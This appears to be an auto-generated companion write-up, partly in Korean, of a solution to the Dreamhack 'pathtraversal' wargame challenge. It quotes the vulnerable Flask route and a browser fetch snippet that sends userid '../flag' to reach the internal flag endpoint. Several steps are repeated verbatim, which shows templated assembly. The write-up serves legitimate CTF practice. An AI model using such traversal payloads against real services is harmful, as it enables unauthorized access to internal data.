# pathtraversal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D8A1E86F2095549`
> Repository: korkeep/CTF
> Original path: level1/pathtraversal/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/pathtraversal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** CTF
**Difficulty:** 

## Description

문제 URL: https://dreamhack.io/wargame/challenges/12 사용자의 정보를 조회하는 API 서버입니다. Path Traversal 취약점을 이용해 /api/flag에 있는 플래그를 획득하세요!

## Concept

문제 URL: https://dreamhack.io/wargame/challenges/12 사용자의 정보를 조회하는 API 서버입니다. Path Traversal 취약점을 이용해 /api/flag에 있는 플래그를 획득하세요!

## Objective

Reproduce the documented solution for pathtraversal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Solve (command 2)
- Solve (command 3)

## Phases

### exploitation: Solve

1. 화면에서 ../flag 입력 시 users 딕셔너리 키 검색을 통해 확인하므로, {} 리턴함 2. Chrome 개발자모드를 이용해서, js fetch를 이용해 요청 전송 3. 응답에서 flag 확인가능

```py
@app.route('/api/user/')
@internal_api
def get_flag(uid):
    try:
        info = users[uid]  # 여기서 uid는 'userid'로 전달되는 값입니다.
    except:
        info = {}
    return json.dumps(info)
```

### exploitation: Solve (command 2)

1. 화면에서 ../flag 입력 시 users 딕셔너리 키 검색을 통해 확인하므로, {} 리턴함 2. Chrome 개발자모드를 이용해서, js fetch를 이용해 요청 전송 3. 응답에서 flag 확인가능

```js
let userid = '../flag';

// POST 요청 보내기
fetch('/get_info', {
    method: 'POST', // 요청 방식 (POST)
    headers: {
        'Content-Type': 'application/x-www-form-urlencoded', // 요청 헤더 설정
    },
    body: new URLSearchParams({
        'userid': userid // 폼 데이터로 userid 전송
    })
})
.then(response => response.text())  // 서버의 응답을 텍스트로 처리
.then(data => {
    // 서버에서 받은 응답 처리 (예: 화면에 표시)
    console.log(data);
})
.catch(error => {
    // 에러 처리
    console.error('Error:', error);
});
```

### exploitation: Solve (command 3)

1. 화면에서 ../flag 입력 시 users 딕셔너리 키 검색을 통해 확인하므로, {} 리턴함 2. Chrome 개발자모드를 이용해서, js fetch를 이용해 요청 전송 3. 응답에서 flag 확인가능

Documented artifact:
Get User Info
  <REDACTED_FLAG>

## Source

- Repository: `korkeep/CTF`
- Path: `level1/pathtraversal/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/pathtraversal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
